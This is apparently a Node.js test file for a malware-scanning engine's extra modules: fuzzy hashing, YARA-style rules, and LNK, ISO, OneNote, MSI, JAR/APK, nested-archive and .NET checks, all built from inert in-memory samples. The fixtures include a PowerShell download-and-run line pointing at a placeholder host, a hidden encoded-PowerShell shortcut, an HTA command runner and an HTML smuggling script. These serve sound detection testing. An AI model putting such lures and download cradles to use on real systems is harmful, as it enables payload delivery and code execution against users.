/* Tests for the extra analyzer modules: fuzzy hash, YARA-style packs, LNK/ISO/OneNote/MSI/JAR/.NET/nested-archive checks,
   score explanation, benign context, known-good hashes, sample comparison and report additions.
   Run from the site folder:  node tests/analyze_extra.test.js
   All samples are built in memory from harmless text; nothing is executed. */
const path = require("path"), fs = require("fs"), R = path.join(__dirname, "..");
const A = require(path.join(R, "analyze_engine.js")); require(path.join(R, "analyze_extra.js"));
const cfg = JSON.parse(fs.readFileSync(path.join(R, "analyze_rules.json"), "utf8")), Fz = A.fuzzy, Y = A.yara;
let n = 0, fails = 0; function ok(name, cond, extra) { n++; if (!cond) { fails++; console.log("FAIL", name, extra === undefined ? "" : (typeof extra === "string" ? extra : JSON.stringify(extra).slice(0, 300))); } }
const te = s => new TextEncoder().encode(s), ids = r => r.findings.map(f => f.id);
const u16 = v => [v & 255, (v >> 8) & 255], u32 = v => [v & 255, (v >>> 8) & 255, (v >>> 16) & 255, (v >>> 24) & 255];
function cat(...p) { let t = 0; p.forEach(x => t += x.length); const o = new Uint8Array(t); let q = 0; p.forEach(x => { o.set(x, q); q += x.length; }); return o; }
function crc32(b) { let c, t = crc32.t; if (!t) { t = crc32.t = []; for (let k = 0; k < 256; k++) { c = k; for (let j = 0; j < 8; j++) c = c & 1 ? 0xEDB88320 ^ (c >>> 1) : c >>> 1; t[k] = c >>> 0; } } let r = 0xffffffff; for (let i = 0; i < b.length; i++) r = t[(r ^ b[i]) & 255] ^ (r >>> 8); return (r ^ 0xffffffff) >>> 0; }
/* stored (uncompressed) zip; opts.overlap makes two entries point at the same data, opts.enc marks entry 1 encrypted */
function zip(files, o) {
  o = o || {}; const parts = [], cds = []; let off = 0;
  files.forEach((f, i) => { const d = typeof f.data === "string" ? te(f.data) : f.data, nm = te(f.name), lh = new Uint8Array([0x50, 0x4b, 3, 4, 20, 0, (o.enc && i === 0) ? 1 : 0, 0, 0, 0, 0, 0, 0, 0, ...u32(crc32(d)), ...u32(d.length), ...u32(d.length), ...u16(nm.length), 0, 0]); parts.push(lh, nm, d);
    cds.push({ nm, d, off, enc: o.enc && i === 0 }); off += lh.length + nm.length + d.length; });
  let cd = []; cds.forEach(c => { cd.push(new Uint8Array([0x50, 0x4b, 1, 2, 20, 0, 20, 0, c.enc ? 1 : 0, 0, 0, 0, 0, 0, 0, 0, ...u32(crc32(c.d)), ...u32(c.d.length), ...u32(c.d.length), ...u16(c.nm.length), 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, ...u32(c.off)]), c.nm); });
  const cdb = cat(...cd), end = new Uint8Array([0x50, 0x4b, 5, 6, 0, 0, 0, 0, ...u16(files.length), ...u16(files.length), ...u32(cdb.length), ...u32(off), 0, 0]);
  return cat(...parts, cdb, end);
}

(async () => {
  /* ---------- fuzzy hash ---------- */
  const base = te(Array.from({ length: 4000 }, (_, i) => "line " + i + " of the sample program " + (i * 7919 % 1000)).join("\n"));
  const h1 = Fz.hash(base), v = Buffer.from(base); for (let i = 100; i < v.length; i += 4000) v[i] = 88; const h2 = Fz.hash(new Uint8Array(v));
  ok("fuzzy format", /^\d+:[A-Za-z0-9+\/]{1,64}:[A-Za-z0-9+\/]{0,32}$/.test(h1), h1);
  ok("fuzzy identical = 100", Fz.compare(h1, h1) === 100);
  ok("fuzzy small edit scores high", Fz.compare(h1, h2) >= 60, [h1, h2, Fz.compare(h1, h2)]);
  const rnd = new Uint8Array(200000); for (let i = 0; i < rnd.length; i++) rnd[i] = (Math.sin(i * 12.9898) * 43758.5453 * 255) & 255;
  ok("fuzzy unrelated scores 0", Fz.compare(h1, Fz.hash(rnd)) === 0);
  ok("fuzzy rejects junk", Fz.compare("x", h1) === 0 && Fz.compare("3:a", "3:b:c") === 0);

  /* ---------- score explanation, context, fuzzy and cmp on a text result ---------- */
  const ps = "# Licensed under the MIT License\nSet-StrictMode -Version Latest\nIEX (New-Object Net.WebClient).DownloadString('http://example.invalid/p.txt')\n";
  let r = await A.analyzeBytes(te(ps), { cfg, name: "install.ps1" });
  ok("text path now has a verdict", r.verdict && /high|suspicious/.test(r.verdict.level), r.verdict);
  ok("verdict carries parts", r.verdict.parts.length >= 1 && r.verdict.bands.length === 4 && typeof r.verdict.raw === "number");
  const ex = A.explain(r.verdict, cfg);
  ok("explain gives lines", ex.lines.length >= 2 && ex.parts[0].weight >= ex.parts[ex.parts.length - 1].weight, ex.lines);
  ok("explain shows override", !r.verdict.forced || /Override/.test(ex.lines.join(" ")));
  const ctxIds = (r.context || []).map(c => c.id); ok("context: licence + ps style", ctxIds.indexOf("license_header") > -1 && ctxIds.indexOf("ps_module_style") > -1, ctxIds);
  ok("context never changes verdict", r.verdict.level !== "none");
  ok("ssdeep present on the file result", /^\d+:/.test((r.hashes || {}).ssdeep || ""), r.hashes);
  const s = JSON.parse(A.toJSON(r)); ok("summary has explanation + context", s.explanation && s.context && s.explanation.parts.length === r.verdict.parts.length);
  r.caseNotes = "Seen in ticket 42"; const md = A.toMarkdown(r); ok("markdown has score, context, notes", /## Why this score/.test(md) && /## Context that can explain findings/.test(md) && /Seen in ticket 42/.test(md));

  /* ---------- YARA packs through the analyzer ---------- */
  const pack = Y.parse('rule Argos_Test_Marker { meta: description = "harmless test marker" severity = "high" attack = "T1059" strings: $a = "ARGOS-TEST-MARKER-001" $b = "second" nocase condition: $a and $b }\nrule Needs_Module { condition: pe.is_dll() }');
  ok("pack parsed", pack.rules.length === 2 && pack.errors.length === 0);
  r = await A.analyzeBytes(te("hello ARGOS-TEST-MARKER-001 and SECOND thing, plain text"), { cfg, name: "n.txt", yara: pack.rules });
  ok("yara finding raised with meta", r.findings.some(f => f.id === "yara_Argos_Test_Marker" && f.sev === "high" && f.attack === "T1059" && /harmless/.test(f.why)), ids(r));
  ok("unsupported rule is reported not hidden", r.notes.some(x => /could not be run/.test(x)) && r.details.yara.skipped.length === 1, r.notes);
  r = await A.analyzeBytes(te("hello ARGOS-TEST-MARKER-001 only"), { cfg, name: "n.txt", yara: pack.rules }); ok("yara condition false = no finding", !ids(r).some(i => /^yara_/.test(i)));
  const tr = A.analyzeText("x ARGOS-TEST-MARKER-001 and second", { cfg, name: "a.txt", yara: pack.rules }); ok("yara works on the paste path", tr.findings.some(f => f.id === "yara_Argos_Test_Marker"));

  /* ---------- LNK ---------- */
  function lnk(o) {
    const h = new Uint8Array(76); h.set(u32(0x4c), 0); h.set([1, 0x14, 2, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46], 4); const fl = 0x80 | 0x08 | 0x20 | (o.icon ? 0x40 : 0) | 2; h.set(u32(fl), 0x14); h.set(u32(o.show || 1), 0x3c);
    const tgt = te(o.target + "\0"), li = new Uint8Array(28 + tgt.length + 1); li.set(u32(li.length), 0); li.set(u32(28), 4); li.set(u32(1), 8); li.set(u32(28), 16); li.set(u32(28 + tgt.length), 24); li.set(tgt, 28);
    const su = s => { const b = new Uint8Array(2 + s.length * 2); b.set(u16(s.length), 0); for (let i = 0; i < s.length; i++) b.set(u16(s.charCodeAt(i)), 2 + i * 2); return b; };
    const parts = [h, li, su(o.relative || ""), su(o.args || "")]; if (o.icon) parts.push(su(o.icon));
    parts.push(new Uint8Array(u32(0))); if (o.trailing) parts.push(o.trailing); return cat(...parts);
  }
  const trail = te("powershell -nop -w hidden -enc AAAA\n".repeat(60));
  r = await A.analyzeBytes(lnk({ target: "C:\\Windows\\System32\\cmd.exe", relative: "..\\..\\Windows\\System32\\cmd.exe", args: "/c powershell -nop -w hidden -enc JABhAD0AMQA=", icon: "C:\\Windows\\System32\\shell32.dll,1", show: 7, trailing: trail }), { cfg, name: "Invoice.pdf.lnk" });
  ok("lnk type", r.type.type === "lnk", r.type);
  ok("lnk interpreter finding", ids(r).indexOf("lnk_interpreter") > -1 && r.findings.find(f => f.id === "lnk_interpreter").sev === "high", ids(r));
  ok("lnk hidden + icon disguise + trailing", ["lnk_hidden_window", "lnk_icon_disguise", "lnk_trailing_data"].every(i => ids(r).indexOf(i) > -1), ids(r));
  ok("lnk command line is rule-scanned", ids(r).indexOf("ps_encoded_command") > -1 || ids(r).indexOf("ps_hidden_noprofile") > -1, ids(r));
  ok("lnk details", r.details.lnk && /cmd\.exe/i.test(r.details.lnk.target) && r.details.lnk.trailing.size > 1000, r.details.lnk);
  r = await A.analyzeBytes(lnk({ target: "C:\\Program Files\\App\\app.exe", args: "" }), { cfg, name: "App.lnk" }); ok("plain shortcut is not flagged as interpreter", ids(r).indexOf("lnk_interpreter") < 0, ids(r));

  /* ---------- ISO ---------- */
  function iso(files) {
    const SEC = 2048, buf = new Uint8Array(SEC * 40); const pv = 16 * SEC; buf[pv] = 1; buf.set(te("CD001"), pv + 1); buf[pv + 6] = 1; const rootLba = 20;
    const rec = (name, lba, size, dir) => { const nm = te(name), len = 33 + nm.length + (nm.length % 2 ? 0 : 1), b = new Uint8Array(len); b[0] = len; b.set(u32(lba), 2); b.set(u32(size), 10); b[25] = dir ? 2 : 0; b[32] = nm.length; b.set(nm, 33); return b; };
    const rr = rec("\0", rootLba, SEC, true); buf.set(rr, pv + 156); buf.set(u32(rootLba), pv + 158); buf.set(u32(SEC), pv + 166);
    const vt = 17 * SEC; buf[vt] = 255; buf.set(te("CD001"), vt + 1);
    let p = rootLba * SEC; [rec("\0", rootLba, SEC, true), rec("\x01", rootLba, SEC, true)].forEach(x => { buf.set(x, p); p += x.length; });
    files.forEach((f, i) => { const rc = rec(f + ";1", 30 + i, 100, false); buf.set(rc, p); p += rc.length; }); return buf;
  }
  r = await A.analyzeBytes(iso(["DOCUMENT.LNK", "PAYLOAD.EXE"]), { cfg, name: "scan.iso" });
  ok("iso listed", r.details.iso && r.details.iso.count === 2 && /PAYLOAD\.EXE/.test(JSON.stringify(r.details.iso.files)), r.details.iso);
  ok("iso findings", ids(r).indexOf("iso_container") > -1 && ids(r).indexOf("iso_lnk_lure") > -1, ids(r));
  r = await A.analyzeBytes(iso(["README.TXT"]), { cfg, name: "disc.iso" }); ok("benign iso is low", ids(r).indexOf("iso_lnk_lure") < 0 && r.findings.find(f => f.id === "iso_container").sev === "low", ids(r));

  /* ---------- OneNote ---------- */
  const ONE = [0xE4, 0x52, 0x5C, 0x7B, 0x8C, 0xD8, 0xA7, 0x4D, 0xAE, 0xB1, 0x53, 0x78, 0xD0, 0x29, 0x96, 0xD3], OFILE = [0xE7, 0x16, 0xE3, 0xBD, 0x65, 0x26, 0x11, 0x45, 0xA4, 0xC4, 0x8D, 0x4D, 0x0B, 0x7A, 0x9E, 0xAC];
  const att = d => cat(new Uint8Array(OFILE), new Uint8Array([...u32(d.length), 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]), d, new Uint8Array(16));
  const hta = te("<html><hta:application id=x><script language=vbscript>CreateObject(\"WScript.Shell\").Run \"cmd /c calc\"</script>");
  const note = cat(new Uint8Array(ONE), new Uint8Array(1000), att(hta), new Uint8Array(40));
  r = await A.analyzeBytes(note, { cfg, name: "Invoice.one" });
  ok("onenote type", r.type.type === "onenote", r.type);
  ok("onenote attachment found and high", r.findings.some(f => f.id === "onenote_embedded" && f.sev === "high"), ids(r));
  ok("onenote attachment is rule-scanned (hta rule)", ids(r).indexOf("hta_application") > -1, ids(r));
  r = await A.analyzeBytes(cat(new Uint8Array(ONE), new Uint8Array(500), att(te("PNGDATA-just-a-picture-placeholder".repeat(5)))), { cfg, name: "n.one" }); ok("onenote with only data is low", r.findings.find(f => f.id === "onenote_embedded").sev === "low", ids(r));

  /* ---------- HTA and HTML smuggling rules ---------- */
  r = await A.analyzeBytes(te("<html><head><hta:application id='a'/></head><script language='VBScript'>x=1</script></html>"), { cfg, name: "u.hta" });
  ok("hta type + rule", r.type.type === "hta" && ids(r).indexOf("hta_application") > -1, [r.type, ids(r)]);
  const smug = "<script>var d='" + "QUJD".repeat(120) + "';var b=new Blob([Uint8Array.from(atob(d),c=>c.charCodeAt(0))]);var a=document.createElement('a');a.href=URL.createObjectURL(b);a.download='doc.iso';a.click()</script>";
  r = await A.analyzeBytes(te(smug), { cfg, name: "page.html" }); ok("html smuggling found", ids(r).indexOf("html_smuggling") > -1, ids(r));

  /* ---------- MSI (OLE with encoded table names) ---------- */
  function cfb(streams) {
    const SS = 512, ents = [{ name: "Root Entry", type: 5, data: new Uint8Array(0) }].concat(streams.map(s => ({ name: s.name, type: 2, data: s.data })));
    const dirSecs = Math.ceil(ents.length / 4), dataSecs = ents.map(e => e.type === 2 ? Math.ceil(Math.max(e.data.length, 4096) / SS) : 0), nSec = 1 + dirSecs + dataSecs.reduce((a, b) => a + b, 0);
    const fat = new Uint32Array(128).fill(0xffffffff); fat[0] = 0xfffffffd; for (let i = 0; i < dirSecs; i++) fat[1 + i] = i === dirSecs - 1 ? 0xfffffffe : 2 + i;
    let next = 1 + dirSecs; const starts = ents.map((e, i) => { if (e.type !== 2) return 0xfffffffe; const s = next, c = dataSecs[i]; for (let k = 0; k < c; k++) fat[s + k] = k === c - 1 ? 0xfffffffe : s + k + 1; next += c; return s; });
    const out = new Uint8Array(512 + nSec * SS), hd = out; hd.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], 0); hd.set(u16(0x3e), 24); hd.set(u16(3), 26); hd.set(u16(0xfffe), 28); hd.set(u16(9), 30); hd.set(u16(6), 32);
    hd.set(u32(1), 44); hd.set(u32(1), 48); hd.set(u32(4096), 56); hd.set(u32(0xfffffffe), 60); hd.set(u32(0xfffffffe), 68); hd.fill(0xff, 76, 512); hd.set(u32(0), 76);
    out.set(new Uint8Array(fat.buffer), 512);
    ents.forEach((e, i) => { const o = 512 + (1 + Math.floor(i / 4)) * SS + (i % 4) * 128; for (let k = 0; k < e.name.length; k++) out.set(u16(e.name.charCodeAt(k)), o + k * 2); out.set(u16((e.name.length + 1) * 2), o + 64); out[o + 66] = e.type; out[o + 67] = 1; out.set(u32(0xffffffff), o + 68); out.set(u32(i === 0 ? (ents.length > 1 ? 1 : 0xffffffff) : 0xffffffff), o + 76); out.set(u32(i > 0 && i < ents.length - 1 ? i + 1 : 0xffffffff), o + 72); out.set(u32(starts[i]), o + 116); out.set(u32(e.data.length), o + 120); });
    ents.forEach((e, i) => { if (e.type === 2) out.set(e.data, 512 + (starts[i]) * SS); }); return out;
  }
  const ALPH = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz._", enc = nm => { let o = "\u4840"; for (let i = 0; i < nm.length; i += 2) { const a = ALPH.indexOf(nm[i]), b = i + 1 < nm.length ? ALPH.indexOf(nm[i + 1]) : -1; o += b >= 0 ? String.fromCharCode(0x3800 + (b << 6) + a) : String.fromCharCode(0x4800 + a); } return o; };
  const A_ = require(path.join(R, "analyze_formats.js")); ok("msi name decode", A_.msiName(enc("CustomAction")) === "!CustomAction", A_.msiName(enc("CustomAction")));
  const pad = d => { const o = new Uint8Array(4200); o.set(d); return o; }, mz = new Uint8Array(4200); mz[0] = 0x4d; mz[1] = 0x5a;
  const msi = cfb([{ name: enc("CustomAction"), data: pad(te("x")) }, { name: enc("Property"), data: pad(te("y")) }, { name: "Binary." + "helper", data: mz }]);
  const cp = A.parseCFB(msi); ok("test cfb parses", cp.ok && cp.entries.length === 3, cp.entries && cp.entries.map(e => e.path));
  r = await A.analyzeBytes(msi, { cfg, name: "setup.msi" });
  ok("msi detected, custom actions and embedded exe", ids(r).indexOf("msi_package") > -1 && ids(r).indexOf("msi_custom_actions") > -1 && ids(r).indexOf("msi_embedded_pe") > -1, ids(r));

  /* ---------- JAR / APK ---------- */
  const cls = s => cat(new Uint8Array([0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 52]), te(s));
  const jar = zip([{ name: "META-INF/MANIFEST.MF", data: "Manifest-Version: 1.0\nMain-Class: a.b\nPremain-Class: a.Agent\n" }, { name: "a/b.class", data: cls("java/lang/Runtime getRuntime exec java/net/URLClassLoader defineClass java/net/URL cmd.exe /c calc") }]);
  r = await A.analyzeBytes(jar, { cfg, name: "tool.jar" });
  ok("jar findings", ["jar_exec", "jar_classloader", "jar_net_load", "jar_agent", "jar_shell_strings"].every(i => ids(r).indexOf(i) > -1), ids(r));
  ok("jar details", r.details.jar && r.details.jar.main === "a.b", r.details.jar);
  const apk = zip([{ name: "AndroidManifest.xml", data: "android.permission.SEND_SMS android.permission.BIND_ACCESSIBILITY_SERVICE" }, { name: "classes.dex", data: "dex\n035" }]);
  r = await A.analyzeBytes(apk, { cfg, name: "app.apk" }); ok("apk banker permissions", ids(r).indexOf("apk_banker_perms") > -1, ids(r));

  /* ---------- archives: nested, overlap, encrypted ---------- */
  const inner2 = zip([{ name: "run.exe", data: "MZ-not-really" }]), inner1 = zip([{ name: "level2.zip", data: inner2 }]), outer = zip([{ name: "level1.zip", data: inner1 }, { name: "readme.txt", data: "hi" }]);
  r = await A.analyzeBytes(outer, { cfg, name: "bundle.zip" });
  ok("nested archives found", ids(r).indexOf("archive_nested") > -1 && r.details.nested.length >= 2, ids(r));
  ok("dangerous file inside nested archive", ids(r).indexOf("archive_nested_dangerous") > -1 && /run\.exe/.test(JSON.stringify(r.findings.find(f => f.id === "archive_nested_dangerous").matches)), ids(r));
  const zz = Buffer.from(zip([{ name: "a.txt", data: "AAAA".repeat(500) }, { name: "b.txt", data: "BBBB".repeat(500) }])), cdOff = zz.readUInt32LE(zz.length - 6); zz.writeUInt32LE(0, cdOff + 51 + 42); /* second entry now points at the first entry's data */
  r = await A.analyzeBytes(new Uint8Array(zz), { cfg, name: "o.zip" }); ok("overlapping entries flagged", ids(r).indexOf("zip_overlap") > -1, ids(r));
  r = await A.analyzeBytes(zip([{ name: "secret.docx", data: "x" }, { name: "b.txt", data: "y" }], { enc: true }), { cfg, name: "e.zip" }); ok("encrypted entries still flagged", ids(r).indexOf("zip_encrypted") > -1, ids(r));

  /* ---------- .NET metadata ---------- */
  function dotnet(strs) {
    const pe = Buffer.alloc(0x1000); pe.write("MZ", 0); pe.writeUInt32LE(0x80, 0x3c); pe.write("PE\0\0", 0x80); pe.writeUInt16LE(0x14c, 0x84); pe.writeUInt16LE(1, 0x86); pe.writeUInt32LE(1700000000, 0x88); pe.writeUInt16LE(0xe0, 0x94); pe.writeUInt16LE(0x102, 0x96);
    const oh = 0x98; pe.writeUInt16LE(0x10b, oh); pe.writeUInt32LE(0x1000, oh + 16); pe.writeUInt16LE(3, oh + 68); pe.writeUInt32LE(16, oh + 92); pe.writeUInt32LE(0x1000, oh + 96 + 14 * 8); pe.writeUInt32LE(72, oh + 96 + 14 * 8 + 4);
    const sh = oh + 0xe0; pe.write(".text", sh); pe.writeUInt32LE(0x800, sh + 8); pe.writeUInt32LE(0x1000, sh + 12); pe.writeUInt32LE(0x800, sh + 16); pe.writeUInt32LE(0x400, sh + 20); pe.writeUInt32LE(0x60000020, sh + 36);
    const base = 0x400; pe.writeUInt32LE(72, base); pe.writeUInt16LE(2, base + 4); pe.writeUInt16LE(5, base + 6); pe.writeUInt32LE(0x1100, base + 8); pe.writeUInt32LE(0x300, base + 12);
    const m = base + 0x100; pe.writeUInt32LE(0x424A5342, m); pe.writeUInt16LE(1, m + 4); pe.writeUInt16LE(1, m + 6); pe.writeUInt32LE(0, m + 8); pe.writeUInt32LE(12, m + 12); pe.write("v4.0.30319\0\0", m + 16); pe.writeUInt16LE(0, m + 28); pe.writeUInt16LE(2, m + 30);
    const sdata = Buffer.from("\0" + strs.join("\0") + "\0"), hdrEnd = m + 32 + 20 + 16; let p = m + 32;
    pe.writeUInt32LE(hdrEnd - m, p); pe.writeUInt32LE(sdata.length, p + 4); pe.write("#Strings\0\0\0\0", p + 8); p += 20; pe.writeUInt32LE(hdrEnd - m + sdata.length, p); pe.writeUInt32LE(16, p + 4); pe.write("#GUID\0\0\0", p + 8);
    sdata.copy(pe, hdrEnd); Buffer.from("0123456789abcdef").copy(pe, hdrEnd + sdata.length); return new Uint8Array(pe);
  }
  r = await A.analyzeBytes(dotnet(["ConfusedByAttribute", "Assembly", "Load", "FromBase64String", "GetManifestResourceStream", "VirtualAlloc", "WriteProcessMemory", "CreateRemoteThread"]), { cfg, name: "x.exe" });
  ok(".net metadata parsed", r.details.dotnet && r.details.dotnet.runtime === "v4.0.30319" && r.details.dotnet.obfuscator.indexOf("ConfuserEx") > -1 && r.details.dotnet.mvid, r.details.dotnet);
  ok(".net findings", ["dotnet_obfuscated", "dotnet_loader", "dotnet_pinvoke_injection"].every(i => ids(r).indexOf(i) > -1), ids(r));

  /* ---------- known-good and compare ---------- */
  const a1 = await A.analyzeBytes(te("print('hello')\n".repeat(80)), { cfg, name: "tool.py" }), sha = a1.hashes.sha256;
  await A.checkKnownGood(a1, async url => url === "data/known_good/" + A.shard(sha) + ".json" ? { [sha]: { n: "Hello tool", s: "my list" } } : null);
  ok("known-good by shard", a1.knownGood && a1.knownGood.name === "Hello tool", a1.knownGood);
  const a2 = await A.analyzeBytes(te("print('other')"), { cfg, name: "o.py" }); await A.checkKnownGood(a2, async () => null, { [a2.hashes.md5]: { n: "mine" } }); ok("known-good by local list", a2.knownGood && a2.knownGood.name === "mine");
  const a3 = await A.analyzeBytes(te("print('zzz')"), { cfg, name: "z.py" }); await A.checkKnownGood(a3, async () => null); ok("no known-good = no flag", !a3.knownGood);
  ok("known-good in summary and markdown", JSON.parse(A.toJSON(a1)).known_good && /Known-good hash match/.test(A.toMarkdown(a1)));
  const b1 = await A.analyzeBytes(te(base ? Buffer.from(base).toString("latin1") : ""), { cfg, name: "a.txt" }), b2 = await A.analyzeBytes(new Uint8Array(v), { cfg, name: "b.txt" }), cmp = A.compare(b1, b2);
  ok("compare sees related files", cmp.fuzzy >= 60 && cmp.relation !== "no sign of relation" && cmp.stringOverlap > 0.5, cmp);
  const cmpSame = A.compare(b1, b1); ok("compare identical", cmpSame.identical && cmpSame.relation === "identical");
  const cmpSum = A.compare(JSON.parse(A.toJSON(b1)), JSON.parse(A.toJSON(b2))); ok("compare works on saved reports", cmpSum.fuzzy === cmp.fuzzy && cmpSum.stringOverlap != null, cmpSum);
  const c1 = await A.analyzeBytes(te("IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"), { cfg, name: "c.ps1" }), c2 = await A.analyzeBytes(te("Write-Host hello"), { cfg, name: "d.ps1" }), cmp2 = A.compare(c1, c2);
  ok("compare lists findings only in one", cmp2.findings.onlyA.length >= 1 && cmp2.findings.onlyB.length === 0 && cmp2.relation !== "identical", cmp2.findings);

  /* ---------- hostile input never throws ---------- */
  for (const [nm, b] of [["trunc.lnk", lnk({ target: "x" }).subarray(0, 90)], ["bad.iso", cat(new Uint8Array(0x8000), te("\x01CD001"), new Uint8Array(3000).fill(255))], ["bad.one", cat(new Uint8Array(ONE), new Uint8Array(OFILE), new Uint8Array([255, 255, 255, 255, 0, 0, 0, 0]))], ["bad.msi", msi.subarray(0, 700)], ["bad.jar", zip([{ name: "META-INF/MANIFEST.MF", data: "x" }, { name: "q.class", data: "short" }])], ["dn.exe", dotnet([]).subarray(0, 0x520)]]) {
    let ok2 = true, e; try { const q = await A.analyzeBytes(b, { cfg, name: nm }); ok2 = !!q.verdict; } catch (er) { ok2 = false; e = er; } ok("hostile " + nm + " does not throw", ok2, e && e.message);
  }
  console.log(n + " checks, " + fails + " failure(s)"); console.log(fails ? "FAIL" : "PASS"); process.exit(fails ? 1 : 0);
})().catch(e => { console.log("CRASH", e); process.exit(1); });
